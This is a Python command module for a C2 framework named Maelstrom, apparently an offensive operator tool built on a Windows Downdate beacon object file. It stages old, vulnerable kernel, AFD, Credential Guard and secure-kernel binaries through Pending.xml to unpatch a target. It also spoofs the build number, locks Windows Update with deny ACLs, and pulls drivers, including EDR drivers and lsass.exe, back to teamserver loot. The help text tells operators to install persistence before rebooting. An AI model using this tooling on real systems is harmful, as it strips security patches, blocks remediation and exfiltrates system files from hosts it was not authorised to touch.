"""Maelstrom downdate — Windows Downdate BOF (unpatch via Pending.xml/poqexec) + build spoof + driver collector.

Better than upstream Leviev PoC:
- suite-coherent WinSxS resolution (one shared oldest revision for the whole file group, refuses mixed-CU by default)
- backup of current files before staging + manifest-driven `downdate rollback` (also restores TrustedInstaller start type)
- explicit --confirm gate for real stage/rollback/spoof; --dry-run validates without writing; NO auto-reboot without --reboot
- auto upload of older source binaries straight from Kali disk to target staging dir before BOF runs
- `downdate collect` copies target drivers/DLLs to target staging and automatically pulls them to teamserver loot via download

Dual MOP (tools/mop.py script registry) and GUI (Load Script, no module-level Packer needed).
"""
from maelstrom import Demon, RegisterCommand

try:
    from maelstrom import CTX as _CTX_IMPORTED
except ImportError:
    _CTX_IMPORTED = None

CTX = _CTX_IMPORTED if _CTX_IMPORTED is not None else {}

import __main__
import builtins
import hashlib
import time
import base64
import http.client
import json
import os
from struct import pack
from urllib.parse import urlparse


def _ctx_get(key, default=None):
    try:
        if isinstance(CTX, dict):
            return CTX.get(key, default)
        return CTX[key] if key in CTX else default
    except Exception:
        return default


def _make_packer():
    import maelstrom as _m
    cls = getattr(_m, "Packer", None)
    if cls is None:
        cls = getattr(__main__, "Packer", None)
    if cls is None:
        cls = getattr(builtins, "Packer", None)
    if cls is None:
        class _FallbackPacker:
            def __init__(self):
                self.buf = b""
                self.size = 0
            def addint(self, v):
                self.buf += pack("<i", int(v))
                self.size += 4
            def addstr(self, s):
                b = str(s or "").encode("utf-8")
                self.buf += pack("<L", len(b) + 1) + b + b"\x00"
                self.size += 4 + len(b) + 1
            def getbuffer(self):
                return pack("<L", self.size) + self.buf
        cls = _FallbackPacker
    return cls()


CMD_INFO, CMD_STAGE, CMD_ROLLBACK, CMD_COLLECT, CMD_SPOOF, CMD_LOCKDOWN, CMD_UNLOCK = 0, 1, 2, 3, 4, 5, 6
F_REBOOT, F_DRYRUN, F_COHERENT, F_FORCE, F_NO_TI_START, F_RESTORE_VER, F_LK_SOFT, F_CLEAR_PENDING, F_LK_STOP = 1, 2, 4, 8, 16, 32, 64, 128, 256
F_COL_FIND, F_COL_ALL = 512, 1024

SYS32 = "C:\\Windows\\System32"

PRESETS = {
    # Core kernel suite without .mui (language resource only; omitting .mui makes suite coherence stricter on code files)
    "kernel": [
        SYS32 + "\\ntoskrnl.exe",
        SYS32 + "\\ci.dll",
        SYS32 + "\\drivers\\ntfs.sys",
        SYS32 + "\\drivers\\fltmgr.sys",
    ],
    # Full upstream Kernel-Suite preset including MUI files
    "kernel-suite": [
        SYS32 + "\\ntoskrnl.exe",
        SYS32 + "\\drivers\\ntfs.sys",
        SYS32 + "\\drivers\\en-US\\ntfs.sys.mui",
        SYS32 + "\\drivers\\FltMgr.sys",
        SYS32 + "\\drivers\\en-US\\FltMgr.sys.mui",
        SYS32 + "\\ci.dll",
        SYS32 + "\\en-US\\ci.dll.mui",
    ],
    # CVE-2023-21768 AFD driver
    "afd": [SYS32 + "\\drivers\\afd.sys"],
    # Hyper-V hypervisor + loader suite
    "hv": [SYS32 + "\\hvax64.exe", SYS32 + "\\hvix64.exe", SYS32 + "\\hvloader.dll"],
    # Credential Guard EoP CVE-2022-34709 pair
    "credguard": [SYS32 + "\\KerbClientShared.dll", SYS32 + "\\LsaIso.exe"],
    # Secure kernel + CI.dll (uses oldest WinSxS versions, NOT upstream's crafted invalid_securekernel.exe)
    "sk": [SYS32 + "\\securekernel.exe", SYS32 + "\\ci.dll"],
}

COLLECT_PRESETS = {
    "afd": [SYS32 + "\\drivers\\afd.sys"],
    "clfs": [SYS32 + "\\drivers\\clfs.sys"],
    "lpe-drivers": [
        SYS32 + "\\drivers\\afd.sys",
        SYS32 + "\\drivers\\clfs.sys",
        SYS32 + "\\drivers\\ntfs.sys",
        SYS32 + "\\drivers\\http.sys",
        SYS32 + "\\drivers\\tcpip.sys",
        SYS32 + "\\win32k.sys",
        SYS32 + "\\win32kfull.sys",
        SYS32 + "\\drivers\\dxgkrnl.sys",
    ],
    "core": [
        SYS32 + "\\ntoskrnl.exe",
        SYS32 + "\\ci.dll",
        SYS32 + "\\ntdll.dll",
        SYS32 + "\\securekernel.exe",
        SYS32 + "\\lsass.exe",
        SYS32 + "\\drivers\\fltmgr.sys",
        SYS32 + "\\drivers\\ntfs.sys",
    ],
    "kernel": PRESETS["kernel"],
}

HELP_TEXT = r"""downdate — Windows component downgrade via Windows Update (Pending.xml + poqexec), build spoof & driver collector

Usage:
  downdate info
  downdate presets
  downdate stage (--preset NAME | --file DST [--src SRC] | --pair SRC=DST) [flags]
  downdate rollback [--backup-dir DIR] [--reboot] [--reboot-timeout SEC] --confirm
  downdate collect (--preset PNAME | --file SPEC [--file SPEC...] | --find PATTERN) [flags]
    SPEC can be a full path OR a bare filename (auto-resolved in drivers/System32/WinSxS/DriverStore).
    --all          collect ALL distinct versions of each named file from WinSxS + DriverStore (diffing)
    --find PAT     find .sys files matching PAT in System32\drivers and Program Files (1st/2nd levels, EDR drivers)
    --outdir DIR   target staging dir | --no-download: leave on target without auto-pull into loot
    Collector uses SeBackupPrivilege + FILE_FLAG_BACKUP_SEMANTICS + full share flags to read ACL/handle-protected
    files and computes SHA-256 in-stream; wrapper downloads files to teamserver loot and verifies SHA-256.
  downdate spoof --build NUM --ubr NUM [--dry-run] --confirm
  downdate spoof --restore --confirm
  downdate lockdown [--soft] [--stop-services] [--dry-run] --confirm
  downdate unlock [--light] [--clear-pending] [--dry-run] --confirm

Presets (stage, default --src auto from WinSxS):
  kernel       ntoskrnl.exe, ci.dll, ntfs.sys, fltmgr.sys (code files, suite-coherent)
  kernel-suite full Leviev Kernel-Suite including .mui files
  afd          afd.sys (CVE-2023-21768 target family)
  hv           hvax64.exe, hvix64.exe, hvloader.dll
  credguard    KerbClientShared.dll, LsaIso.exe
  sk           securekernel.exe, ci.dll

Flags for stage:
  --src auto|PATH     'auto' (default) picks oldest revision from C:\Windows\WinSxS.
                      If SRC exists on Kali filesystem it is uploaded to target automatically first.
  --coherent          (default ON for multi-file presets) require ONE shared WinSxS revision across group
  --force             allow mixed-revision fallback / source >= destination / VBS warning override
  --dry-run           validate plan, versions, coherence and show commands — write NOTHING to disk/registry
  --backup-dir DIR    default C:\ProgramData\downdate\backup (copies kept, never overwritten by later runs)
  --no-ti-start       do not change TrustedInstaller service start type
  --reboot            reboot host after staging (default OFF — you must reboot manually)
  --reboot-timeout S  seconds before reboot when --reboot given (default 5)
  --confirm           required for real stage/rollback/spoof

collect presets: lpe-drivers (afd, clfs, ntfs, http, tcpip, win32k, win32kfull, dxgkrnl), afd, clfs, core, kernel
  In MOP, collect automatically downloads staged copies to teamserver loot via native `download`.
  Files are copied with sharing flags (SeBackup not required for readable system drivers/DLLs; works as admin/SYSTEM).

lockdown modes (protect Windows Update from auto-patching after/before downgrade):
  default (HARD): Start=4 for wuauserv, UsoSvc, WaaSMedicSvc, BITS, DoSvc (+ uhssvc if present),
                  ACL Deny on service registry keys (no writes/creates/deletes even for SYSTEM),
                  AU\NoAutoUpdate=1 and AUOptions=1 policies. Fast & session-safe by default (no blocking ControlService).
                --stop-services  also try to stop running services via ControlService (opt-in: can block on SCM locks).
                  Original Start values and full original DACLs are backed up once in
                  C:\ProgramData\downdate\lockdown\ (never overwritten by repeat lockdowns).
  --soft        same but WITHOUT registry ACL Deny (services can be reconfigured by admin).
  unlock (default = STRONG 'pewniaczek', works even WITHOUT our backup or against other blockers):
                takes ownership of service keys when needed (WRITE_OWNER / SeTakeOwnershipPrivilege),
                writes a fresh clean DACL (Full Control for SYSTEM & Administrators, read for Everyone) removing
                ALL Deny ACEs even from broken/empty DACLs, restores Start via BOTH registry and SCM with
                read-back verification, restores original key owner from backup if present, cleans blocking policies (NoAutoUpdate, AUOptions, SetDisableUXWUAccess,
                DisableWindowsUpdateAccess), verifies TrustedInstaller not disabled, checks wuaueng.dll/wuapi.dll/
                WaaSMedicSvc.dll (restores from *_BAK.dll/.bak/.old if renamed by a blocker), enables key WU/Orchestrator/
                WaaSMedic scheduled tasks and trigger-starts core update services. Prints PASS/PARTIAL summary.
  --light       skips restoring original key owner from backup (still cleans DACLs, Start and policies).
  --clear-pending  also remove PoqexecCmdline and PendingXmlIdentifier (cancels our staged Pending.xml before reboot).
  --dry-run     show exact plan and write nothing.

Note: reboot drops current C2 session. Install backup persistence BEFORE rebooting (see README/operator notes).
      `spoof` changes registry CurrentBuild/CurrentBuildNumber/UBR only; RtlGetVersion still returns ntoskrnl version.
"""


def _kit_dir():
    cands = []
    env = os.environ.get("MAELSTROM_DOWNDATE")
    if env:
        cands.append(env)
    try:
        cands.append(os.path.dirname(os.path.abspath(__file__)))
    except (NameError, TypeError):
        pass
    cands.append(os.path.expanduser("~/github/maelstrom/modules/downdate"))
    for d in cands:
        if d and os.path.isfile(os.path.join(d, "ObjectFiles", "downdate.x64.o")):
            return os.path.abspath(d)
    for d in cands:
        if d:
            return os.path.abspath(d)
    return os.path.expanduser("~/github/maelstrom/modules/downdate")


def _is_x64(demon):
    return (demon.ProcessArch or "x64").lower() in ("x64", "x86_64", "amd64")


def _mop_token():
    tok = os.environ.get("MAELSTROM_MOP_TOKEN", "").strip()
    if tok:
        return tok
    p = os.path.expanduser("~/github/maelstrom/data/mop.token")
    try:
        if os.path.isfile(p):
            return open(p, "r", encoding="utf-8").read().strip()
    except OSError:
        pass
    return ""


def _mop_http_task(demonID, cmd, args, line, wait=60):
    """Send native MOP task with explicit JSON args (space-safe) to TS MOP endpoint. Returns (ok, data)."""
    base = os.environ.get("MAELSTROM_MOP_URL") or "http://127.0.0.1:40157"
    if "://" not in base:
        base = "http://" + base
    u = urlparse(base)
    host = u.hostname or "127.0.0.1"
    port = u.port or 40157
    tok = _mop_token()
    headers = {"Content-Type": "application/json"}
    if tok:
        headers["Authorization"] = "Bearer " + tok
    body = {"cmd": cmd, "line": line, "args": args, "confirm": True, "wait": int(wait)}
    try:
        if u.scheme == "https":
            conn = http.client.HTTPSConnection(host, port, timeout=int(wait) + 20, context=None)
        else:
            conn = http.client.HTTPConnection(host, port, timeout=int(wait) + 20)
        conn.request("POST", "/v1/sessions/%s/tasks" % demonID, body=json.dumps(body), headers=headers)
        res = conn.getresponse()
        raw = res.read().decode("utf-8", "replace")
        conn.close()
        try:
            data = json.loads(raw)
        except Exception:
            data = {"raw": raw}
        return (200 <= res.status < 300), data
    except Exception:
        return False, {}


def _extract_output_text(obj, depth=0):
    if depth > 5 or obj is None:
        return ""
    if isinstance(obj, str):
        s = obj
        try:
            dec = base64.b64decode(s, validate=False).decode("utf-8")
            if dec and dec.strip():
                s = dec
        except Exception:
            pass
        try:
            v = json.loads(s)
            return _extract_output_text(v, depth + 1)
        except Exception:
            pass
        if isinstance(obj, str) and obj.startswith("{") and '"Output"' in obj:
            return ""
        return obj
    if isinstance(obj, list):
        parts = []
        for item in obj:
            t = _extract_output_text(item, depth + 1)
            if t:
                parts.append(t)
        return "".join(parts)
    if isinstance(obj, dict):
        if isinstance(obj.get("outputs"), list):
            return _extract_output_text(obj["outputs"], depth + 1)
        if isinstance(obj.get("data"), dict):
            return _extract_output_text(obj["data"], depth + 1)
        for k in ("Output", "output", "Message", "message", "text", "stdout"):
            v = obj.get(k)
            if isinstance(v, str) and v:
                return _extract_output_text(v, depth + 1)
        for k in ("result", "data", "task"):
            v = obj.get(k)
            if isinstance(v, dict):
                r = _extract_output_text(v, depth + 1)
                if r:
                    return r
    return ""


def _parse_kv(demon, param, spec_bool, spec_val):
    cfg = {v: False for v in spec_bool.values()}
    for v in spec_val.values():
        cfg[v] = None
    cfg["_pos"] = []
    items = [str(x) for x in param]
    i = 0
    while i < len(items):
        tok = items[i]
        low = tok.lower()
        if low in spec_bool:
            cfg[spec_bool[low]] = True
            i += 1
            continue
        if low in spec_val:
            key = spec_val[low]
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "%s requires a value" % tok)
                return None
            cfg[key] = items[i + 1]
            i += 2
            continue
        if low == "--confirm":
            i += 1
            continue
        if low.startswith("--"):
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown flag %s" % tok)
            return None
        cfg["_pos"].append(tok)
        i += 1
    return cfg


def _run_bof(demon, label, cmd_id, flags, timeout, backup_dir, out_dir, pairs, sbuild="", ubr=0, wait=120):
    obj = os.path.join(_kit_dir(), "ObjectFiles", "downdate.x64.o")
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "missing BOF %s — run make -C modules/downdate" % obj)
        return False

    pk = _make_packer()
    pk.addint(cmd_id)
    pk.addint(flags)
    pk.addint(int(timeout))
    pk.addstr(backup_dir or "")
    pk.addstr(out_dir or "")
    pk.addint(len(pairs))
    pk.addstr(sbuild or "")
    pk.addint(int(ubr))
    for src, dst in pairs:
        pk.addstr(src)
        pk.addstr(dst)

    # GUI Packer compatibility check (real GUI Packer uses addstr/addint like ours)
    buf = pk.getbuffer()

    CTX["script_line"] = label
    CTX["task_line"] = label
    CTX["error"] = ""
    # In MOP _inline reads CTX["wait"] and blocks for output; default to generous window for WinSxS scans
    prev_wait = _ctx_get("wait")
    if prev_wait is None or (isinstance(prev_wait, int) and prev_wait < 45):
        CTX["wait"] = wait
    TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, label)
    ok = demon.InlineExecute(TaskID, "go", obj, buf, False)
    if prev_wait is None:
        CTX["wait"] = prev_wait
    if ok is False and _ctx_get("error"):
        return False
    return _ctx_get("last") if _ctx_get("last") is not None else TaskID


def dd_info(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    return _run_bof(demon, "downdate info", CMD_INFO, 0, 5, "", "", [], wait=45)


def dd_presets(demonID, *param):
    demon = Demon(demonID)
    lines = ["downdate stage presets (src defaults to auto = oldest WinSxS revision):"]
    for k, v in sorted(PRESETS.items()):
        lines.append("  %-13s %s" % (k, ", ".join(os.path.basename(p) for p in v)))
    lines.append("downdate collect presets:")
    for k, v in sorted(COLLECT_PRESETS.items()):
        lines.append("  %-13s %s" % (k, ", ".join(os.path.basename(p) for p in v)))
    demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(lines))
    return True


def _parse_pairs(demon, cfg, presets):
    pairs = []
    preset = cfg.get("preset")
    if preset:
        if preset not in presets:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown preset %r — run `downdate presets`" % preset)
            return None
        for dst in presets[preset]:
            pairs.append([cfg.get("src") or "auto", dst])
    for f in cfg.get("_files") or []:
        pairs.append([cfg.get("src") or "auto", f])
    for p in cfg.get("_pairs") or []:
        if "=" not in p:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "--pair expects SRC=DST (e.g. auto=C:\\Windows\\System32\\drivers\\afd.sys)")
            return None
        s, d = p.split("=", 1)
        pairs.append([s.strip() or "auto", d.strip()])
    # Support positional single pair: SRC DST or just DST
    pos = cfg.get("_pos") or []
    if pos:
        if len(pos) == 1:
            pairs.append(["auto", pos[0]])
        elif len(pos) == 2:
            pairs.append([pos[0], pos[1]])
        else:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "too many positional arguments — use --file / --pair / --preset")
            return None
    if cfg.get("src") and not preset and not cfg.get("_files") and not cfg.get("_pairs") and not pos:
        # --src with no --file? ignore gracefully
        pass
    if not pairs or len(pairs) > 16:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "need 1..16 files/pairs (presets, --file, --pair SRC=DST)")
        return None
    return pairs


def _upload_local_sources(demon, pairs):
    """For each src that is a file on Kali (not 'auto' and not Windows path), upload to target ProgramData staging."""
    uploaded = []
    for src, dst in pairs:
        if src.lower() == "auto" or not os.path.isfile(src):
            uploaded.append([src, dst])
            continue
        base = os.path.basename(src)
        remote = "C:\\ProgramData\\downdate\\src\\" + base
        line = "upload %s %s" % (src, remote)
        ok, data = _mop_http_task(demon.DemonID, "upload", {"local": src, "remote": remote}, line, wait=120)
        if ok and not (isinstance(data, dict) and data.get("error")):
            demon.ConsoleWrite(demon.CONSOLE_INFO, "[+] Uploaded local source %s -> %s" % (src, remote))
            uploaded.append([remote, dst])
        else:
            demon.ConsoleWrite(
                demon.CONSOLE_ERROR,
                "Auto-upload of local file %s failed (not on MOP HTTP or task error). Upload manually:\n  %s\n"
                "then pass the target path as --src." % (src, line),
            )
            return None
    return uploaded


def dd_stage(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    # Support `downdate --preset ...` direct via main dispatcher
    sb = {
        "--reboot": "reboot", "--dry-run": "dry", "--coherent": "coh", "--no-coherent": "nocoh",
        "--force": "force", "--no-ti-start": "noti", "--confirm": "confirm",
    }
    sv = {"--preset": "preset", "--src": "src", "--backup-dir": "bdir", "--reboot-timeout": "rtime"}
    items_clean = []
    files, prs = [], []
    i = 0
    while i < len(items):
        if items[i] in ("--file",):
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "--file requires path")
                return False
            files.append(items[i + 1]); i += 2; continue
        if items[i] in ("--pair",):
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "--pair requires SRC=DST")
                return False
            prs.append(items[i + 1]); i += 2; continue
        items_clean.append(items[i]); i += 1
    cfg = _parse_kv(demon, items_clean, sb, sv)
    if cfg is None:
        return False
    cfg["_files"] = files
    cfg["_pairs"] = prs

    pairs = _parse_pairs(demon, cfg, PRESETS)
    if not pairs:
        return False

    dry = bool(cfg["dry"])
    confirmed = bool(cfg.get("confirm")) or bool(_ctx_get("confirm")) or ("--confirm" in items)
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate stage modifies boot-time servicing. Pass --confirm (or use --dry-run first).")
        return False

    try:
        rtime = int(cfg.get("rtime") or 5)
    except ValueError:
        rtime = 5

    pairs = _upload_local_sources(demon, pairs)
    if pairs is None:
        return False

    flags = 0
    if cfg["reboot"] and not dry:
        flags |= F_REBOOT
    if dry:
        flags |= F_DRYRUN
    if cfg["coh"] or (not cfg["nocoh"] and len(pairs) > 1):
        flags |= F_COHERENT
    if cfg["force"]:
        flags |= F_FORCE
    if cfg["noti"]:
        flags |= F_NO_TI_START

    bdir = cfg.get("bdir") or ""
    label = "downdate stage" + (" DRY-RUN" if dry else "") + (" [preset %s]" % cfg["preset"] if cfg.get("preset") else "")
    return _run_bof(demon, label, CMD_STAGE, flags, rtime, bdir, "", pairs, wait=180)


def dd_rollback(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    sb = {"--reboot": "reboot", "--dry-run": "dry", "--no-ti-start": "noti", "--confirm": "confirm"}
    sv = {"--backup-dir": "bdir", "--reboot-timeout": "rtime"}
    files = []
    cleaned = []
    i = 0
    while i < len(items):
        if items[i] == "--file" and i + 1 < len(items):
            files.append(items[i + 1]); i += 2; continue
        cleaned.append(items[i]); i += 1
    cfg = _parse_kv(demon, cleaned, sb, sv)
    if cfg is None:
        return False
    dry = bool(cfg["dry"])
    confirmed = bool(cfg.get("confirm")) or bool(_ctx_get("confirm"))
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate rollback stages boot-time restore. Pass --confirm (or --dry-run).")
        return False
    try:
        rtime = int(cfg.get("rtime") or 5)
    except ValueError:
        rtime = 5
    pairs = [["auto", f] for f in files]
    flags = (F_DRYRUN if dry else 0) | (F_REBOOT if (cfg["reboot"] and not dry) else 0) | (F_NO_TI_START if cfg["noti"] else 0)
    return _run_bof(demon, "downdate rollback", CMD_ROLLBACK, flags, rtime, cfg.get("bdir") or "", "", pairs, wait=60)


def _local_sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def _verify_downloaded_loot(basename, want_sha, timeout_s=12):
    """Find downloaded file in teamserver loot dir and verify SHA-256 against BOF in-stream hash."""
    loot_dir = os.path.expanduser("~/github/maelstrom/data/loot/files")
    if not os.path.isdir(loot_dir):
        return None, "loot dir not found locally (non-local MOP?)"
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        cands = []
        try:
            for fn in os.listdir(loot_dir):
                if fn == basename or fn.startswith(basename + "__"):
                    p = os.path.join(loot_dir, fn)
                    if os.path.isfile(p):
                        cands.append(p)
            cands.sort(key=lambda x: os.path.getmtime(x), reverse=True)
        except OSError:
            pass
        for p in cands:
            try:
                sz = os.path.getsize(p)
                if sz == 0:
                    continue
                if _local_sha256(p) == want_sha.lower():
                    return p, "sha256-verified"
            except OSError:
                pass
        time.sleep(0.7)
    return None, "download not completed/verified in time"


def dd_collect(demonID, *param):
    """Reverse-engineering collector for arbitrary .sys (incl. EDR drivers) and components.

    Supports short file names (auto-resolved in System32/drivers, System32, WinSxS, DriverStore),
    full paths, --all versions from WinSxS/DriverStore, --find PATTERN for .sys across drivers +
    Program Files, and optional SHA-256 verified automatic download into teamserver loot.
    """
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    sb = {"--no-download": "nodl", "--all": "all", "--confirm": "confirm"}
    sv = {"--preset": "preset", "--outdir": "outdir", "--find": "find"}
    files = []
    cleaned = []
    i = 0
    while i < len(items):
        if items[i] == "--file":
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_ERROR, "--file requires path or filename")
                return False
            files.append(items[i + 1]); i += 2; continue
        cleaned.append(items[i]); i += 1
    cfg = _parse_kv(demon, cleaned, sb, sv)
    if cfg is None:
        return False
    cfg["_files"] = files

    find_pat = cfg.get("find") or ""
    pairs = []
    if find_pat:
        # C expands matching .sys files from drivers/Program Files; optional extra explicit files appended
        for f in files:
            pairs.append(["auto", f])
    else:
        pairs = _parse_pairs(demon, cfg, COLLECT_PRESETS)
        if not pairs:
            return False
    pairs = pairs[:64]
    bof_pairs = [["auto", dst] for _, dst in pairs]

    flags = (F_COL_FIND if find_pat else 0) | (F_COL_ALL if cfg.get("all") else 0)
    outdir = cfg.get("outdir") or ""

    if _ctx_get("wait") is None:
        CTX["wait"] = 120
    label = "downdate collect" + (" --find " + find_pat if find_pat else "") + (" --all" if cfg.get("all") else "")
    res = _run_bof(demon, label, CMD_COLLECT, flags, 5, "", outdir, bof_pairs,
                   sbuild=find_pat, wait=150)

    if cfg.get("nodl"):
        return res

    out_text = _extract_output_text(res) if isinstance(res, (dict, list)) else ""
    records = []
    manual = []
    for line in out_text.splitlines():
        if line.startswith("COLLECTED\t"):
            cols = line.rstrip("\r\n").split("\t")
            if len(cols) >= 6:
                outpath, srcpath, sz, ver, sha = cols[1], cols[2], cols[3], cols[4], cols[5]
            elif len(cols) >= 2:
                outpath, srcpath, sz, ver, sha = cols[1], cols[1], "0", "", ""
            else:
                continue
            base = outpath.replace("/", "\\").split("\\")[-1]
            ok, _data = _mop_http_task(demon.DemonID, "download", {"path": outpath}, "download " + outpath, wait=90)
            if not ok:
                manual.append(outpath)
                continue
            local_p, status = _verify_downloaded_loot(base, sha, timeout_s=8) if sha else (None, "downloaded")
            records.append({"staging": outpath, "source": srcpath, "bytes": int(sz or 0), "version": ver,
                            "sha256": sha, "loot_path": local_p or "", "status": status})

    if records:
        ok_cnt = sum(1 for r in records if r.get("loot_path"))
        summary_lines = ["[+] downdate collect exfil: %d/%d file(s) downloaded and SHA-256 verified in teamserver loot." % (ok_cnt, len(records))]
        for r in records:
            summary_lines.append("  %s | ver=%s | %s B | sha256=%s -> %s" % (
                r["source"].split("\\")[-1], r.get("version", ""), r["bytes"], r["sha256"][:16] + "...", r["loot_path"] or r["status"]))
        demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(summary_lines))
        # Append to local reverse index JSON for offline research
        try:
            idx_p = os.path.expanduser("~/github/maelstrom/data/loot/files/downdate_reverse_index.json")
            idx = []
            if os.path.isfile(idx_p):
                idx = json.loads(open(idx_p).read() or "[]")
                if not isinstance(idx, list):
                    idx = []
            for r in records:
                r["host"] = str(getattr(demon, "Computer", "") or "")
            idx.extend(records)
            with open(idx_p, "w", encoding="utf-8") as fh:
                json.dump(idx, fh, indent=2)
        except Exception:
            pass
    if manual:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "Run these natively to pull remaining staged files:\n" +
                           "\n".join("  download %s" % m for m in manual))
    return res


def dd_spoof(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    sb = {"--restore": "restore", "--dry-run": "dry", "--confirm": "confirm"}
    sv = {"--build": "build", "--ubr": "ubr"}
    cfg = _parse_kv(demon, param, sb, sv)
    if cfg is None:
        return False
    dry = bool(cfg["dry"])
    confirmed = bool(cfg.get("confirm")) or bool(_ctx_get("confirm"))
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate spoof writes HKLM CurrentVersion — pass --confirm.")
        return False
    flags = (F_RESTORE_VER if cfg["restore"] else 0) | (F_DRYRUN if dry else 0)
    ubr = 0
    if cfg.get("ubr") is not None:
        try:
            ubr = int(str(cfg["ubr"]), 10)
        except ValueError:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "--ubr must be an integer")
            return False
    return _run_bof(demon, "downdate spoof", CMD_SPOOF, flags, 5, "", "", [],
                    sbuild=cfg.get("build") or "", ubr=ubr, wait=45)


def dd_lockdown(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    soft = any(a.lower() == "--soft" for a in items)
    dry = any(a.lower() == "--dry-run" for a in items)
    stop_svc = any(a.lower() == "--stop-services" for a in items)
    confirmed = bool(_ctx_get("confirm")) or any(a.lower() == "--confirm" for a in items)
    for a in items:
        if a.lower() not in ("--soft", "--dry-run", "--confirm", "--stop-services"):
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown flag %s for lockdown (allowed: --soft --stop-services --dry-run --confirm)" % a)
            return False
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate lockdown changes services and registry ACLs. Pass --confirm (or --dry-run).")
        return False
    flags = (F_DRYRUN if dry else 0) | (F_LK_SOFT if soft else 0) | (F_LK_STOP if stop_svc else 0)
    label = "downdate lockdown" + (" SOFT" if soft else "") + (" --stop-services" if stop_svc else "") + (" DRY-RUN" if dry else "")
    return _run_bof(demon, label, CMD_LOCKDOWN, flags, 5, "", "", [], wait=90)


def dd_unlock(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    dry = any(a.lower() == "--dry-run" for a in items)
    light = any(a.lower() == "--light" for a in items)
    clear_p = any(a.lower() == "--clear-pending" for a in items)
    confirmed = bool(_ctx_get("confirm")) or any(a.lower() == "--confirm" for a in items)
    for a in items:
        if a.lower() not in ("--dry-run", "--confirm", "--light", "--clear-pending"):
            demon.ConsoleWrite(demon.CONSOLE_ERROR,
                               "unknown flag %s for unlock (allowed: --light --clear-pending --dry-run --confirm)" % a)
            return False
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate unlock modifies services, ACLs and policies. Pass --confirm (or --dry-run).")
        return False
    flags = (F_DRYRUN if dry else 0) | (F_LK_SOFT if light else 0) | (F_CLEAR_PENDING if clear_p else 0)
    label = "downdate unlock" + (" LIGHT" if light else " STRONG") + (" --clear-pending" if clear_p else "") + (" DRY-RUN" if dry else "")
    return _run_bof(demon, label, CMD_UNLOCK, flags, 5, "", "", [], wait=120)


def dd_help(demonID, *_param):
    demon = Demon(demonID)
    demon.ConsoleWrite(demon.CONSOLE_INFO, HELP_TEXT)
    return True


def downdate_main(demonID, *param):
    """Single `downdate` command entry (used by GUI console and `downdate` bare key in MOP)."""
    p = list(param or [])
    sub = str(p[0]).lower() if p else "help"
    rest = p[1:] if p else []
    table = {
        "info": dd_info, "status": dd_info,
        "presets": dd_presets,
        "stage": dd_stage, "downgrade": dd_stage,
        "rollback": dd_rollback, "restore": dd_rollback,
        "collect": dd_collect,
        "spoof": dd_spoof, "setver": dd_spoof,
        "lockdown": dd_lockdown, "lock": dd_lockdown,
        "unlock": dd_unlock, "unl": dd_unlock,
        "help": dd_help, "-h": dd_help, "--help": dd_help,
    }
    fn = table.get(sub)
    if fn is None:
        # allow `downdate --preset kernel ...` directly as stage shorthand
        if sub.startswith("--"):
            return dd_stage(demonID, *p)
        demon = Demon(demonID)
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown downdate subcommand %r — run: downdate help" % sub)
        return False
    return fn(demonID, *rest)


RegisterCommand(downdate_main, "", "downdate",
                "Windows Downdate (unpatch via Pending.xml/poqexec) + build spoof + driver collector",
                0, "[info|stage|rollback|collect|spoof|lockdown|unlock|presets|help] ...", "downdate info")

RegisterCommand(dd_info, "downdate", "info", "Show OS build (registry + RtlGetVersion), VBS, TI state and pending servicing state",
                0, "", "downdate info")
RegisterCommand(dd_stage, "downdate", "stage",
                "Stage file downgrade via Pending.xml/poqexec with suite-coherent WinSxS and backup (--confirm, --reboot optional)",
                0, "(--preset kernel|afd|hv|credguard|sk|kernel-suite | --file DST [--src SRC] | --pair SRC=DST) [--dry-run] [--reboot] --confirm",
